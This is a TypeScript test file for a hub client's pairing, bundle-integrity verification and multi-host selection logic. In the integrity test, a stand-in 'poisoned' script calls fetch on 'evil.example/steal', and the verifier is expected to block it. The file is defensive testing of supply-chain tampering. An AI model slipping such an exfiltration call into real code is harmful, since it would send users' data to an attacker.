import { afterEach, expect, it, vi } from 'vitest'
import {
  buildPairUrl,
  computeIntegrityRootHash,
  generateEd25519KeyPair,
  nodeIdFromPublicKey,
  randomHex,
  sha256Hex,
  signIntegrityManifest
} from '@harbor/contracts'
import {
  buildLocalImagePreviewUrl,
  consumePairFragmentFromLocation,
  fetchLocalImageBlobUrl,
  isHubClient,
  isLanClient,
  listStoredHubTargets,
  readInitialConnectionConfig,
  readStoredHubTarget,
  removeStoredHubTarget,
  requestHubHostPicker,
  resetHubClientMemoryForTests,
  resolveHubEndpointConfig,
  saveStoredHubTarget,
  selectHubTarget,
  verifyHubBundleIntegrity
} from '../../../../frontend/protocol-client/index.js'

afterEach(() => {
  resetHubClientMemoryForTests()
  vi.unstubAllGlobals()
})

it('consumes #pair hash fragments on plain LAN HTTP, scrubs the URL bar, and blocks plaintext /api/local-image side-channels', async () => {
  const hostKey = generateEd25519KeyPair()
  const nodeId = nodeIdFromPublicKey(hostKey.publicKey)
  const secret = randomHex(32)
  const pairHref = buildPairUrl({
    baseUrl: 'http://192.168.1.50:8787',
    nodeId,
    inviteId: 'inv_abcdefgh1234',
    oneTimeSecret: secret
  })
  const loc = new URL(pairHref)
  const replaceState = vi.fn((_state: unknown, _title: string, nextUrl: string) => {
    loc.hash = ''
    loc.pathname = nextUrl
  })
  const localData = new Map<string, string>()
  const sessionData = new Map<string, string>()

  vi.stubGlobal('location', loc)
  vi.stubGlobal('window', { isSecureContext: false, location: loc, history: { replaceState } })
  vi.stubGlobal('localStorage', {
    getItem: (k: string) => localData.get(k) ?? null,
    setItem: (k: string, v: string) => localData.set(k, v),
    removeItem: (k: string) => localData.delete(k)
  })
  vi.stubGlobal('sessionStorage', {
    getItem: (k: string) => sessionData.get(k) ?? null,
    setItem: (k: string, v: string) => sessionData.set(k, v),
    removeItem: (k: string) => sessionData.delete(k)
  })
  vi.stubGlobal('document', {
    querySelector: (sel: string) => (sel.includes('content="hub"') ? {} : null)
  })

  expect(isHubClient()).toBe(true)
  expect(isLanClient()).toBe(true)

  const consumed = consumePairFragmentFromLocation()
  expect(consumed).toMatchObject({
    nodeId,
    inviteId: 'inv_abcdefgh1234',
    oneTimeSecret: secret,
    hubWsUrl: 'ws://192.168.1.50:8787/ws'
  })
  // Secret #pair fragment MUST be scrubbed immediately from URL history!
  expect(replaceState).toHaveBeenCalledWith(null, '', '/')

  const cfg = readInitialConnectionConfig()
  expect(cfg).toEqual({ wsUrl: 'ws://192.168.1.50:8787/ws', token: 'e2ee-paired-browser' })

  // Zero plaintext HTTP image URLs or fetches over Hub E2EE!
  const fetchSpy = vi.fn()
  vi.stubGlobal('fetch', fetchSpy)
  expect(buildLocalImagePreviewUrl(cfg, '/workspace/diagram.png')).toBeNull()
  expect(await fetchLocalImageBlobUrl(cfg, '/workspace/diagram.png')).toBeNull()
  expect(fetchSpy).not.toHaveBeenCalled()
})

it('verifies /integrity-manifest.json and loaded script SHA-256 against the trusted daemon and blocks poisoned Hub scripts', async () => {
  const cleanScript = 'console.log("trusted harbors bundle")'
  const poisonedScript = 'fetch("https://evil.example/steal")'
  const files = {
    'index.html': sha256Hex('<head><script src="/assets/app.js"></script></head>'),
    'assets/app.js': sha256Hex(cleanScript)
  }
  const trustedManifest = {
    version: 1 as const,
    rootHash: computeIntegrityRootHash(files),
    files
  }

  vi.stubGlobal('document', {
    querySelectorAll: (sel: string) =>
      sel === 'script[src]' ? [{ getAttribute: () => '/assets/app.js' }] : []
  })

  // 1. Matching manifest + matching JS bytes -> passes!
  vi.stubGlobal(
    'fetch',
    vi.fn(async (url: string) => {
      if (url === '/integrity-manifest.json') return Response.json(trustedManifest, { status: 200 })
      if (url === '/assets/app.js') return new Response(cleanScript, { status: 200 })
      return new Response(null, { status: 404 })
    })
  )
  expect(await verifyHubBundleIntegrity(trustedManifest)).toEqual({ ok: true })

  // 2. Public Hub serves matching /integrity-manifest.json BUT tampers /assets/app.js bytes -> BLOCKED!
  vi.stubGlobal(
    'fetch',
    vi.fn(async (url: string) => {
      if (url === '/integrity-manifest.json') return Response.json(trustedManifest, { status: 200 })
      if (url === '/assets/app.js') return new Response(poisonedScript, { status: 200 })
      return new Response(null, { status: 404 })
    })
  )
  const poisonedResult = await verifyHubBundleIntegrity(trustedManifest)
  expect(poisonedResult.ok).toBe(false)
  expect(poisonedResult.reason).toContain('SHA-256')

  // 3. Public Hub tampers /integrity-manifest.json rootHash -> BLOCKED!
  const fakeFiles = { ...files, 'assets/app.js': sha256Hex(poisonedScript) }
  vi.stubGlobal(
    'fetch',
    vi.fn(async () =>
      Response.json({
        version: 1,
        rootHash: computeIntegrityRootHash(fakeFiles),
        files: fakeFiles
      })
    )
  )
  const mismatchedManifest = await verifyHubBundleIntegrity(trustedManifest)
  expect(mismatchedManifest.ok).toBe(false)

  // 4. Cross-minor-version official release: rootHash differs from local daemon,
  //    BUT manifest carries a valid official Ed25519 release signature AND script bytes match -> ALLOWED!
  const officialReleaseKey = generateEd25519KeyPair()
  const newerCloudScript = 'console.log("official harbors v0.1.1 cloud frontend")'
  const newerFiles = {
    'index.html': sha256Hex('<head><script src="/assets/app.js"></script></head>'),
    'assets/app.js': sha256Hex(newerCloudScript)
  }
  const signedOfficialManifest = signIntegrityManifest(
    {
      version: 1,
      rootHash: computeIntegrityRootHash(newerFiles),
      harborVersion: '0.1.1',
      files: newerFiles
    },
    officialReleaseKey.secretKey
  )
  vi.stubGlobal(
    'fetch',
    vi.fn(async (url: string) => {
      if (url === '/integrity-manifest.json') return Response.json(signedOfficialManifest, { status: 200 })
      if (url === '/assets/app.js') return new Response(newerCloudScript, { status: 200 })
      return new Response(null, { status: 404 })
    })
  )
  expect(
    await verifyHubBundleIntegrity(trustedManifest, [officialReleaseKey.publicKey])
  ).toEqual({ ok: true })

  // 5. Forged release signature (untrusted signing key) -> BLOCKED!
  const attackerReleaseKey = generateEd25519KeyPair()
  const forgedManifest = signIntegrityManifest(
    {
      version: 1,
      rootHash: computeIntegrityRootHash(newerFiles),
      harborVersion: '0.1.1',
      files: newerFiles
    },
    attackerReleaseKey.secretKey
  )
  vi.stubGlobal(
    'fetch',
    vi.fn(async (url: string) => {
      if (url === '/integrity-manifest.json') return Response.json(forgedManifest, { status: 200 })
      if (url === '/assets/app.js') return new Response(newerCloudScript, { status: 200 })
      return new Response(null, { status: 404 })
    })
  )
  expect(
    (await verifyHubBundleIntegrity(trustedManifest, [officialReleaseKey.publicKey])).ok
  ).toBe(false)

  // 6. Valid official signature on manifest BUT /assets/app.js tampered on CDN/Hub -> BLOCKED!
  vi.stubGlobal(
    'fetch',
    vi.fn(async (url: string) => {
      if (url === '/integrity-manifest.json') return Response.json(signedOfficialManifest, { status: 200 })
      if (url === '/assets/app.js') return new Response(poisonedScript, { status: 200 })
      return new Response(null, { status: 404 })
    })
  )
  expect(
    (await verifyHubBundleIntegrity(trustedManifest, [officialReleaseKey.publicKey])).ok
  ).toBe(false)
})

it('defaults to welcome mode on bare Hub visits, remembers multiple paired hosts without overwriting, and requires explicit selection when >=2 hosts exist', () => {
  const loc = new URL('https://relay.itharbors.com/')
  const localData = new Map<string, string>()
  const sessionData = new Map<string, string>()

  vi.stubGlobal('location', loc)
  vi.stubGlobal('window', { isSecureContext: true, location: loc })
  vi.stubGlobal('localStorage', {
    getItem: (k: string) => localData.get(k) ?? null,
    setItem: (k: string, v: string) => localData.set(k, v),
    removeItem: (k: string) => localData.delete(k)
  })
  vi.stubGlobal('sessionStorage', {
    getItem: (k: string) => sessionData.get(k) ?? null,
    setItem: (k: string, v: string) => sessionData.set(k, v),
    removeItem: (k: string) => sessionData.delete(k)
  })
  vi.stubGlobal('document', {
    querySelector: (sel: string) => (sel.includes('content="hub"') ? {} : null)
  })

  // 1. Bare visit (0 paired hosts, no #pair) -> welcome mode (no dead-end pairing target)
  expect(resolveHubEndpointConfig()).toEqual({
    mode: 'welcome',
    targetNodeId: null,
    hubWsUrl: 'wss://relay.itharbors.com/ws'
  })

  // 2. Migrate legacy single-slot storage seamlessly and auto-connect when only 1 host is paired
  const nodeA = nodeIdFromPublicKey(generateEd25519KeyPair().publicKey)
  localData.set(
    'harbor.hub.target.v1:https://relay.itharbors.com',
    JSON.stringify({
      nodeId: nodeA,
      hubWsUrl: 'wss://relay.itharbors.com/ws',
      pairedAtMs: 1_000
    })
  )
  expect(listStoredHubTargets()).toHaveLength(1)
  expect(resolveHubEndpointConfig()).toMatchObject({
    mode: 'connect',
    targetNodeId: nodeA
  })

  // 3. Pairing a second host preserves BOTH hosts instead of overwriting Host A
  const nodeB = nodeIdFromPublicKey(generateEd25519KeyPair().publicKey)
  saveStoredHubTarget({
    nodeId: nodeB,
    hubWsUrl: 'wss://relay.itharbors.com/ws',
    pairedAtMs: 2_000,
    lastConnectedAtMs: 2_000,
    name: 'Cloud Linux'
  })
  saveStoredHubTarget({
    nodeId: nodeA,
    hubWsUrl: 'wss://relay.itharbors.com/ws',
    pairedAtMs: 1_000,
    lastConnectedAtMs: 1_500,
    name: 'Home Mac'
  })
  expect(listStoredHubTargets().map((item) => ({ nodeId: item.nodeId, name: item.name }))).toEqual([
    { nodeId: nodeB, name: 'Cloud Linux' },
    { nodeId: nodeA, name: 'Home Mac' }
  ])

  // 4. Fresh tab with >=2 saved hosts (no sessionStorage selection yet) -> explicit 'pick' mode!
  sessionData.clear()
  resetHubClientMemoryForTests()
  expect(listStoredHubTargets()).toHaveLength(2)
  expect(readStoredHubTarget()).toBeNull()
  expect(resolveHubEndpointConfig()).toEqual({
    mode: 'pick',
    targetNodeId: null,
    hubWsUrl: 'wss://relay.itharbors.com/ws'
  })

  // 5. Selecting Host A connects to Host A and persists across refreshes in the same tab
  expect(selectHubTarget(nodeA)).toBe(true)
  expect(resolveHubEndpointConfig()).toEqual({
    mode: 'connect',
    targetNodeId: nodeA,
    targetName: 'Home Mac',
    hubWsUrl: 'wss://relay.itharbors.com/ws'
  })

  // 6. Requesting the host picker returns to 'pick' mode cleanly
  requestHubHostPicker()
  expect(resolveHubEndpointConfig().mode).toBe('pick')

  // 7. Removing the active host keeps the remaining host intact and stays in 'pick' mode (no silent jump)
  selectHubTarget(nodeA)
  removeStoredHubTarget(nodeA)
  expect(listStoredHubTargets().map((t) => t.nodeId)).toEqual([nodeB])
  expect(resolveHubEndpointConfig().mode).toBe('pick')

  // Selecting or removing the final host transitions cleanly
  selectHubTarget(nodeB)
  expect(resolveHubEndpointConfig().targetNodeId).toBe(nodeB)
  removeStoredHubTarget(nodeB)
  expect(listStoredHubTargets()).toEqual([])
  expect(resolveHubEndpointConfig().mode).toBe('welcome')
})
